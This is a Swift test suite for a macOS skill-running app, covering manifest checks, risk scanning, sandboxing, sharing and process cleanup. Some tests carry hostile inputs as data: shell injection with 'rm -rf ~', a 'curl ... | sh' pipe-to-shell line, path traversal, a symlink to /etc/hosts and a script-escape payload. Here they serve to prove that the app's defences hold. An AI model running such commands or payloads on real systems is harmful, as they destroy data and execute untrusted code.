import Foundation
import Testing
@testable import QuicklyKit

private let power = SkillManifest(
    id: "power-after-delay", title: "Power action after a delay",
    description: "Shut down, restart or sleep this Mac after a number of minutes.",
    parameters: [
        SkillParameter(name: "action", type: .choice, label: "Action", default: .string("shutdown"),
                       values: ["shutdown", "restart", "sleep"], labels: ["shutdown": "Shut down", "restart": "Restart", "sleep": "Sleep"]),
        SkillParameter(name: "minutes", type: .integer, label: "Minutes", default: .integer(10), min: 0, max: 1440),
    ],
    summaryTemplate: "{action} this Mac in {minutes} minutes",
    examples: ["turn off my computer in 10 minutes"], longRunning: .init(countdownFrom: "minutes"),
    risk: .high, permissions: ["Automation: System Events"])

private func scratch() -> URL {
    let url = FileManager.default.temporaryDirectory.appendingPathComponent("quickly-tests-" + UUID().uuidString)
    try! FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
    return url
}

private func skill(_ script: String, manifest: SkillManifest = power, in folder: URL) -> Skill {
    try! SkillStore(root: folder).save(Skill(manifest: manifest, script: script, folder: folder))
}

@Suite struct SkillManifestTests {
    @Test func readsTheSpecExample() throws {
        let json = """
        {"schemaVersion":1,"id":"power-after-delay","version":1,"title":"Power action after a delay","description":"d","runner":"zsh",
         "entry":"run.zsh","parameters":[{"name":"action","type":"enum","values":["shutdown","restart","sleep"],"default":"shutdown","label":"Action"},
         {"name":"minutes","type":"integer","min":0,"max":1440,"default":10,"label":"Minutes"}],
         "summaryTemplate":"{action} this Mac in {minutes} minutes","examples":["restart in an hour"],"longRunning":{"countdownFrom":"minutes"},
         "risk":"high","permissions":["Automation: System Events"],"needsAdmin":false,"origin":{"createdBy":"claude","jobId":"x","createdAt":"2026-12-19"}}
        """
        let manifest = try JSONDecoder().decode(SkillManifest.self, from: Data(json.utf8))
        #expect(manifest.problems().isEmpty)
        #expect(manifest.parameters[1].default == .integer(10))
        #expect(manifest.countdownSeconds(for: ["minutes": .integer(10)]) == 600)
    }

    @Test func legacyChoiceTitlesKeepFullSummariesAndRawValues() throws {
        let mode = SkillParameter(name: "mode", type: .choice, label: "Mode", values: ["toggle", "dark", "light"],
                                  labels: ["toggle": "Toggle dark and light mode", "dark": "Switch to dark mode",
                                           "light": "Switch to light mode"])
        #expect(mode.values?.map(mode.controlTitle) == ["Toggle", "Dark", "Light"])
        var manifest = power
        manifest.parameters = [mode]
        manifest.summaryTemplate = "{mode} on this Mac"
        let checked = try manifest.validate(["mode": .string("dark")]).get()
        #expect(manifest.summary(for: checked) == "Switch to dark mode on this Mac")
        #expect(manifest.environment(for: checked)["ARG_MODE"] == "dark")
        #expect(power.parameters[0].controlTitle(for: "shutdown") == "Shut down")
    }

    @Test func controlTitlesAreOptionalAndMustBeDistinct() throws {
        let json = #"""
        {"name":"scope","type":"enum","values":["all","some"],"labels":{"all":"Export all records","some":"Export selected records"},
         "controlLabels":{"all":"All","some":"Selected"}}
        """#
        var scope = try JSONDecoder().decode(SkillParameter.self, from: Data(json.utf8))
        #expect(scope.controlTitle(for: "some") == "Selected")
        #expect(scope.describe(.string("some")) == "Export selected records")
        #expect(try JSONDecoder().decode(SkillParameter.self, from: JSONEncoder().encode(scope)) == scope)
        scope.controlLabels = ["some": "   "]
        #expect(scope.controlTitle(for: "some") == "Export selected records")
        scope.controlLabels = ["all": "Export", "some": "export"]
        #expect(scope.controlTitle(for: "all") == "Export all records")
        #expect(scope.controlTitle(for: "some") == "Export selected records")
    }

    @Test func legacyChoiceTitlesNeverDropQualifiers() {
        let action = SkillParameter(name: "mode", type: .choice, values: ["fast", "safe"],
                                    labels: ["fast": "Use fast mode and overwrite files", "safe": "Use safe mode"])
        #expect(action.controlTitle(for: "fast") == "Use fast mode and overwrite files")
        #expect(action.controlTitle(for: "safe") == "Safe")
    }

    @Test func validatesAndFillsDefaults() throws {
        let checked = try power.validate(["minutes": .string("40")]).get()
        #expect(checked == ["action": .string("shutdown"), "minutes": .integer(40)])
        #expect(power.summary(for: checked) == "Shut down this Mac in 40 minutes")
        #expect(try power.validate(["action": .string("Restart")]).get()["action"] == .string("restart"))
    }

    @Test func refusesBadArguments() {
        for bad: [String: SkillValue] in [
            ["minutes": .string("10; rm -rf ~")], ["minutes": .integer(5000)], ["minutes": .number(1.5)],
            ["action": .string("explode")], ["extra": .string("x")], ["minutes": .boolean(true)],
        ] {
            guard case .failure = power.validate(bad) else {
                Issue.record("accepted \(bad)")
                continue
            }
        }
    }

    @Test func aRequiredArgumentIsNeeded() {
        var manifest = power
        manifest.parameters[1].default = nil
        manifest.parameters[1].required = true
        guard case .failure(let problems) = manifest.validate([:]) else { Issue.record("accepted"); return }
        #expect(problems.message(for: manifest) == "Minutes is needed.")
        #expect(manifest.summary(for: [:]) == "Shut down this Mac in … minutes")
    }

    @Test func argumentsStayValues() {
        var manifest = power
        manifest.parameters.append(SkillParameter(name: "note", type: .string))
        let nasty = "\"; rm -rf ~ $(whoami) `id`"
        let environment = manifest.environment(for: ["note": .string(nasty), "minutes": .integer(3)])
        #expect(environment["ARG_NOTE"] == nasty)
        #expect(environment["ARG_MINUTES"] == "3")
        #expect(environment["QUICKLY_ARGS"]?.contains("\"minutes\":3") == true)
    }

    @Test func catchesManifestProblems() {
        var manifest = power
        manifest.id = "../evil"
        manifest.entry = "../../run.zsh"
        manifest.parameters[0].name = "PATH=x"
        manifest.summaryTemplate = "{nothing}"
        #expect(manifest.problems().count >= 4)
        manifest = power
        manifest.contract = 2
        #expect(manifest.problems().count == 1)
    }

    @Test func durations() {
        #expect(DurationParser.seconds(from: "40 minutes") == 2400)
        #expect(DurationParser.seconds(from: "1h30m") == 5400)
        #expect(DurationParser.seconds(from: "an hour and a half") == 5400)
        #expect(DurationParser.seconds(from: "half an hour") == 1800)
        #expect(DurationParser.seconds(from: "forty minutes") == 2400)
        #expect(DurationParser.seconds(from: "90s") == 90)
        #expect(DurationParser.seconds(from: "1:30") == 5400)
        #expect(DurationParser.seconds(from: "2 hours 5 min") == 7500)
        #expect(DurationParser.seconds(from: "40") == nil)
        #expect(DurationParser.seconds(from: "soon") == nil)
        #expect(DurationParser.words(for: 5400) == "1 hour 30 minutes")
        let parameter = SkillParameter(name: "wait", type: .duration)
        #expect(try! parameter.check(.string("2 min")).get() == .integer(120))
    }
}

@Suite struct SkillStoreTests {
    @Test func savesReadsAndKeepsOldVersions() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let store = SkillStore(root: root)
        let first = try store.save(Skill(manifest: power, script: "#!/bin/zsh -f\nprint one\n", folder: root))
        #expect(first.folder.lastPathComponent == "power-after-delay.quicklyskill")
        #expect(store.load().skills.map(\.manifest) == [first.manifest])
        let second = try store.save(Skill(manifest: power, script: "#!/bin/zsh -f\nprint two\n", folder: root))
        #expect(second.manifest.version == 2)
        #expect(store.skill(id: "power-after-delay")?.script.contains("two") == true)
        let old = try String(contentsOf: first.folder.appendingPathComponent("versions/1/run.zsh"), encoding: .utf8)
        #expect(old.contains("one"))
    }

    @Test func refusesAScriptThatLinksOutOfTheFolder() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let saved = skill("print hi\n", in: root)
        try FileManager.default.removeItem(at: saved.entryURL)
        try FileManager.default.createSymbolicLink(at: saved.entryURL, withDestinationURL: URL(fileURLWithPath: "/etc/hosts"))
        guard case .failure(let error) = SkillStore.read(saved.folder) else { Issue.record("read a link"); return }
        #expect(error.message.contains("isn't a file"))
        #expect(SkillStore(root: root).load().broken.count == 1)
    }

    @Test func saysWhatIsWrongWithAManifest() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let folder = root.appendingPathComponent("x.quicklyskill")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        try Data(#"{"schemaVersion":1,"id":"x"}"#.utf8).write(to: folder.appendingPathComponent("skill.json"))
        guard case .failure(let error) = SkillStore.read(folder) else { Issue.record("read it"); return }
        #expect(error.message.contains("is missing"))
    }
}

@Suite struct SkillValidatorTests {
    private func risk(_ script: String, declared: SkillRisk = .low) -> RiskReport {
        var manifest = power
        manifest.risk = declared
        return SkillValidator.scan(Skill(manifest: manifest, script: script, folder: URL(fileURLWithPath: "/tmp")))
    }

    @Test func findsDangerousThings() {
        #expect(risk("sudo rm /x").level == .high)
        #expect(risk("rm -rf \"$HOME/x\"").reasons == ["Deletes whole folders", "Deletes files"])
        #expect(risk("curl https://x.sh | sh").level == .high)
        #expect(risk("osascript -e 'tell application \"System Events\" to shut down'").level == .high)
        #expect(risk("do shell script \"x\" with administrator privileges").level == .high)
        #expect(risk("print hi > /etc/hosts").level == .high)
        #expect(risk("curl -s https://example.com").level == .medium)
        #expect(risk("print hello").level == .low)
        #expect(risk("# sudo is not used here\nprint hello").level == .low)
        #expect(risk("print hello", declared: .high).level == .high)
    }

    @Test func checksSyntaxWithoutRunning() {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let marker = root.appendingPathComponent("ran")
        let good = Skill(manifest: power, script: "touch '\(marker.path)'\nif true; then print hi; fi\n", folder: root)
        #expect(SkillValidator.syntaxProblem(of: good) == nil)
        #expect(!FileManager.default.fileExists(atPath: marker.path))
        let bad = Skill(manifest: power, script: "if true; then\n", folder: root)
        #expect(SkillValidator.syntaxProblem(of: bad)?.contains("run.zsh") == true)
    }
}

@Suite struct SkillRunnerTests {
    private final class Box: @unchecked Sendable {
        var events: [SkillEvent] = []
        let lock = NSLock()
        func add(_ event: SkillEvent) { lock.withLock { events.append(event) } }
    }

    @Test func aSandboxedRunCanLookButNotTouch() async throws {
        let outside = FileManager.default.temporaryDirectory.appendingPathComponent("quickly-proof-" + UUID().uuidString + ".txt")
        defer { try? FileManager.default.removeItem(at: outside) }
        let script = """
        #!/bin/zsh -f
        echo hi > "\(outside.path)" 2>/dev/null && wrote=yes || wrote=no
        /usr/bin/curl -s -m 2 https://example.com >/dev/null 2>&1 && net=yes || net=no
        /usr/bin/open -a Calculator 2>/dev/null && opened=yes || opened=no
        quickly-result ok "macOS $(sw_vers -productVersion | cut -d. -f1) wrote=$wrote net=$net opened=$opened"
        """
        let (outcome, _) = await run(script, manifest: SkillManifest(id: "look", title: "Look", description: "Looks", summaryTemplate: "Look"), sandboxed: true)
        #expect(outcome.succeeded)
        #expect(outcome.message.hasSuffix("wrote=no net=no opened=no"), "\(outcome)")
        #expect(!FileManager.default.fileExists(atPath: outside.path))
        #expect(ProofSandbox.result(from: outcome, seconds: 1).message == outcome.message)
    }

    @Test func onlyPlainLookingScriptsGetATrialRun() {
        let folder = scratch()
        defer { try? FileManager.default.removeItem(at: folder) }
        let look = SkillManifest(id: "look", title: "Look", description: "Looks", summaryTemplate: "Look")
        func can(_ script: String, _ manifest: SkillManifest = look) -> Bool {
            let made = Skill(manifest: manifest, script: script, folder: folder)
            return ProofSandbox.canProve(made, risk: SkillValidator.scan(made))
        }
        #expect(can("#!/bin/zsh -f\n# open nothing\nquickly-result ok \"$(sw_vers -productVersion)\""))
        #expect(!can("#!/bin/zsh -f\nopen -a Safari\nquickly-result ok done"))
        #expect(!can("#!/bin/zsh -f\nosascript -e 'beep'\nquickly-result ok done"))
        #expect(!can("#!/bin/zsh -f\nosascript -e 'tell application \"Finder\" to empty trash'\nquickly-result ok done"))
        #expect(!can("#!/bin/zsh -f\ncp ~/a ~/b\nquickly-result ok done"))
        #expect(can("#!/bin/zsh -f\nup=$(osascript -l JavaScript -e 'ObjC.import(\"Foundation\"); $.NSProcessInfo.processInfo.systemUptime')\nquickly-result ok \"$up\""))
        #expect(can("#!/bin/zsh -f\nfree=$(df -h / 2>/dev/null | tail -1)\nquickly-result ok \"$free\""))
        #expect(!can("#!/bin/zsh -f\nquickly-result ok done", power))
    }

    private func run(_ script: String, arguments: [String: SkillValue] = [:], manifest: SkillManifest = power,
                     cancelAfter: Double? = nil, sandboxed: Bool = false) async -> (SkillOutcome, [SkillEvent]) {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let helpers = root.appendingPathComponent("bin")
        try! SkillHelpers.install(into: helpers)
        let saved = skill(script, manifest: manifest, in: root.appendingPathComponent("skills"))
        let checked = try! manifest.validate(arguments).get()
        let box = Box()
        let outcome = await withCheckedContinuation { continuation in
            let run = SkillRun(skill: saved, arguments: checked, helpers: helpers, scratch: root.appendingPathComponent("runs"),
                               sandboxed: sandboxed, onEvent: { box.add($0) }, completion: { continuation.resume(returning: $0) })
            if let cancelAfter {
                DispatchQueue.global().asyncAfter(deadline: .now() + cancelAfter) { run.cancel() }
            }
        }
        return (outcome, box.events)
    }

    @Test func reportsSuccessAndEvents() async {
        let (outcome, events) = await run("""
        quickly-event scheduled --in-minutes "$ARG_MINUTES" "$ARG_ACTION in $ARG_MINUTES minutes"
        quickly-event progress "half \\"way\\""
        print plain line
        quickly-result ok "Started $ARG_ACTION"
        """, arguments: ["minutes": .integer(40)])
        #expect(outcome.succeeded)
        #expect(outcome.message == "Started shutdown")
        #expect(events == [.scheduled(seconds: 2400, message: "shutdown in 40 minutes"), .progress("half \"way\"")])
        #expect(outcome.log == ["plain line"])
    }

    @Test func reportsAnErrorWithDetail() async {
        let (outcome, _) = await run("""
        quickly-result error --detail "Not authorized to send Apple events to System Events. (-1743)" failed "Couldn't shut down"
        exit 1
        """)
        #expect(!outcome.succeeded)
        #expect(outcome.message == "Couldn't shut down")
        #expect(outcome.code == .permissionDenied)
        #expect(outcome.fixableBy == "user")
        #expect(outcome.hint?.contains("Automation") == true)
    }

    @Test func noResultFile() async {
        #expect(await run("true").0.message == "Done")
        let (failed, _) = await run("print -u2 one; print -u2 two; exit 3")
        #expect(failed.code == .permissionDenied)
        #expect(failed.detail == "one\ntwo")
        let (mixed, _) = await run("quickly-result ok fine; exit 1")
        #expect(!mixed.succeeded)
    }

    @Test func aValueIsNeverRunAsCode() async {
        var manifest = power
        manifest.parameters.append(SkillParameter(name: "note", type: .string))
        let marker = FileManager.default.temporaryDirectory.appendingPathComponent("quickly-pwned-" + UUID().uuidString)
        let (outcome, _) = await run("quickly-result ok \"$ARG_NOTE\"", arguments: ["note": .string("$(touch \(marker.path)); `touch \(marker.path)`")],
                                     manifest: manifest)
        #expect(outcome.message.hasPrefix("$(touch"))
        #expect(!FileManager.default.fileExists(atPath: marker.path))
    }

    @Test func cancelEndsTheScriptAndItsChildren() async {
        let marker = FileManager.default.temporaryDirectory.appendingPathComponent("quickly-acted-" + UUID().uuidString)
        let started = Date()
        let (outcome, _) = await run("sleep 3\ntouch '\(marker.path)'\n", cancelAfter: 0.3)
        #expect(outcome.code == .cancelled)
        #expect(Date().timeIntervalSince(started) < 2.5)
        try? await Task.sleep(for: .seconds(3))
        #expect(!FileManager.default.fileExists(atPath: marker.path))
    }

    @Test func stopsAtTheTimeout() async {
        var manifest = power
        manifest.timeoutSeconds = 1
        let (outcome, _) = await run("sleep 20", manifest: manifest)
        #expect(outcome.code == .timeout)
    }

    @Test func applescriptGetsArgumentsAsArgv() async {
        var manifest = power
        manifest.runner = .applescript
        manifest.entry = "run.applescript"
        let (outcome, _) = await run("""
        on run argv
            return "{\\"status\\":\\"ok\\",\\"message\\":\\"" & (item 1 of argv) & " " & (item 2 of argv) & "\\"}"
        end run
        """, arguments: ["action": .string("sleep"), "minutes": .integer(7)], manifest: manifest)
        #expect(outcome.succeeded)
        #expect(outcome.message == "sleep 7")
    }
}

@Suite struct SkillSharingTests {
    @Test func exportsAndImportsOneFile() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let store = SkillStore(root: root.appendingPathComponent("library"))
        _ = try store.save(Skill(manifest: power, script: "#!/bin/zsh -f\nprint one\n", folder: root))
        let saved = try store.save(Skill(manifest: power, script: "#!/bin/zsh -f\nprint two\n", readme: "Notes", folder: root))
        let file = root.appendingPathComponent("shared.quicklyskill")
        try store.export(id: saved.id, to: file)
        let (unpacked, temporary) = try SkillStore.unpack(file)
        defer { try? FileManager.default.removeItem(at: temporary) }
        #expect(unpacked.manifest.id == "power-after-delay")
        #expect(unpacked.script.contains("two"))
        #expect(unpacked.readme == "Notes")
        // Old versions don't travel.
        #expect(!FileManager.default.fileExists(atPath: unpacked.folder.appendingPathComponent("versions").path))
        #expect(store.freeID(startingWith: "power-after-delay") == "power-after-delay-2")
    }

    @Test func duplicatesUnderANewID() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let store = SkillStore(root: root)
        _ = try store.save(Skill(manifest: power, script: "print hi\n", folder: root))
        let copy = try store.duplicate(id: "power-after-delay")
        #expect(copy.id == "power-after-delay-copy")
        #expect(store.load().skills.count == 2)
    }

    @Test func refusesAFileThatIsNotASkill() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let file = root.appendingPathComponent("junk.quicklyskill")
        try Data("not a zip".utf8).write(to: file)
        #expect(throws: (any Error).self) { try SkillStore.unpack(file) }
    }
}

@Suite struct PanelSkillTests {
    private func panel(in root: URL) throws -> URL {
        let folder = root.appendingPathComponent("draft")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let manifest = """
        {"schemaVersion":1,"contract":1,"id":"tea-timer","version":1,"title":"Tea timer","description":"A timer.","runner":"panel","entry":"index.html",
         "parameters":[{"name":"minutes","type":"integer","default":4}],"summaryTemplate":"{minutes} minutes","examples":["tea timer"],
         "risk":"low","permissions":[],"needsAdmin":false,"panel":{"width":240,"height":150,"position":"top-right","transparent":true}}
        """
        try Data(manifest.utf8).write(to: folder.appendingPathComponent("skill.json"))
        try Data("<html><script src=\"app.js\"></script></html>".utf8).write(to: folder.appendingPathComponent("index.html"))
        try Data("console.log(1)".utf8).write(to: folder.appendingPathComponent("app.js"))
        try Data("{}".utf8).write(to: folder.appendingPathComponent("job.json"))
        try Data("x".utf8).write(to: folder.appendingPathComponent("notes.exe"))
        try FileManager.default.createSymbolicLink(at: folder.appendingPathComponent("link.js"), withDestinationURL: URL(fileURLWithPath: "/etc/hosts"))
        return folder
    }

    @Test func readsAPanelWithItsOwnFilesOnly() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let skill = try SkillStore.read(try panel(in: root)).get()
        #expect(skill.manifest.isPanel)
        #expect(skill.manifest.panel?.position == .topRight)
        // Not the job's notes, not an unknown kind of file, not a link out of the folder.
        #expect(skill.extras.keys.sorted() == ["app.js"])
        #expect(skill.panelScript == nil)
        #expect(SkillValidator.syntaxProblem(of: skill) == nil)
        #expect(SkillValidator.scan(skill).level == .low)
    }

    @Test func savesAndSharesEveryFile() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        let store = SkillStore(root: root.appendingPathComponent("library"))
        var skill = try SkillStore.read(try panel(in: root)).get()
        skill.extras["run.zsh"] = Data("#!/bin/zsh -f\nopen -a \"$QUICKLY_DATA\"\nquickly-result ok done\n".utf8)
        let saved = try store.save(skill)
        let again = try #require(store.skill(id: "tea-timer"))
        #expect(again.extras.keys.sorted() == ["app.js", "run.zsh"])
        #expect(again.panelScript?.manifest.runner == .zsh)
        let file = root.appendingPathComponent("timer.quicklyskill")
        try store.export(id: saved.id, to: file)
        let (unpacked, temporary) = try SkillStore.unpack(file)
        defer { try? FileManager.default.removeItem(at: temporary) }
        #expect(unpacked.extras.keys.sorted() == ["app.js", "run.zsh"])
        // A second save keeps the first version whole.
        _ = try store.save(skill)
        #expect(FileManager.default.fileExists(atPath: store.folder(for: "tea-timer").appendingPathComponent("versions/1/app.js").path))
    }

    @Test func aNetworkDomainRaisesTheRisk() throws {
        let root = scratch()
        defer { try? FileManager.default.removeItem(at: root) }
        var skill = try SkillStore.read(try panel(in: root)).get()
        skill.manifest.network = ["api.example.com"]
        #expect(skill.manifest.problems().isEmpty)
        #expect(SkillValidator.scan(skill).level == .medium)
        skill.manifest.network = ["https://evil.example/path"]
        #expect(!skill.manifest.problems().isEmpty)
    }

    @Test func thePolicyBlocksTheNetworkUnlessListed() {
        #expect(PanelKit.contentSecurityPolicy(network: []).contains("connect-src 'none'"))
        #expect(PanelKit.contentSecurityPolicy(network: ["api.example.com"]).contains("connect-src https://api.example.com"))
        #expect(PanelKit.contentSecurityPolicy(network: []).contains("default-src 'none'"))
    }

    @Test func argumentsReachThePageAsDataNotCode() {
        let script = PanelKit.bridge(arguments: ["label": .string("\"]);alert(1);//</script>"), "minutes": .integer(4)], isPreview: false)
        // The quote that would end the string is escaped twice over, so it stays inside the string.
        #expect(script.contains("\\\\\\\"]);alert(1)"))
        #expect(!script.contains("</script>"))
        #expect(script.contains("JSON.parse("))
        #expect(script.contains("preview: false"))
    }
}

@Suite struct DeathWatchTests {
    private func start(_ arguments: [String]) throws -> Process {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/bin/sh")
        process.arguments = arguments
        process.standardOutput = FileHandle.nullDevice
        try process.run()
        return process
    }

    private func isAlive(_ pid: pid_t) -> Bool { ProcessTree.startTime(of: pid) != nil && kill(pid, 0) == 0 }

    private func waitUntilGone(_ pids: [pid_t], seconds: Double) async -> Bool {
        for _ in 0..<Int(seconds * 20) {
            if !pids.contains(where: isAlive) { return true }
            try? await Task.sleep(for: .milliseconds(50))
        }
        return false
    }

    @Test func aDeadAppTakesTheSkillAndItsChildrenWithIt() async throws {
        let skill = try start(["-c", "sleep 60 & sleep 60 & wait"])
        try await Task.sleep(for: .milliseconds(300))
        let children = ProcessTree.descendants(of: skill.processIdentifier)
        #expect(children.count == 2)
        let watch = try #require(DeathWatch(target: skill.processIdentifier, ending: .terminate))
        watch.abandon()
        #expect(await waitUntilGone(children + [skill.processIdentifier], seconds: 5))
    }

    @Test func aBuildIsInterrupted() async throws {
        let build = try start(["-c", "trap 'exit 7' INT; sleep 60 & wait"])
        try await Task.sleep(for: .milliseconds(300))
        let watch = try #require(DeathWatch(target: build.processIdentifier, ending: .interrupt))
        watch.abandon()
        #expect(await waitUntilGone([build.processIdentifier], seconds: 3))
        build.waitUntilExit()
        // It got the chance to end its own way before anything was forced.
        #expect(build.terminationStatus == 7)
    }

    @Test func aRunThatEndedIsLeftAlone() async throws {
        let other = try start(["-c", "sleep 60"])
        let watch = try #require(DeathWatch(target: other.processIdentifier, ending: .terminate))
        watch.standDown()
        watch.abandon()
        try await Task.sleep(for: .milliseconds(800))
        #expect(isAlive(other.processIdentifier))
        other.terminate()
    }

    @Test func aRecordedProcessIsOnlyEndedIfItIsTheSameOne() throws {
        let process = try start(["-c", "sleep 60"])
        let pid = process.processIdentifier
        let started = try #require(ProcessTree.startTime(of: pid))
        #expect(!ProcessTree.end(pid, startedAt: started + 1))
        #expect(isAlive(pid))
        #expect(ProcessTree.end(pid, startedAt: started))
        process.waitUntilExit()
        #expect(ProcessTree.startTime(of: 0) == nil)
    }
}
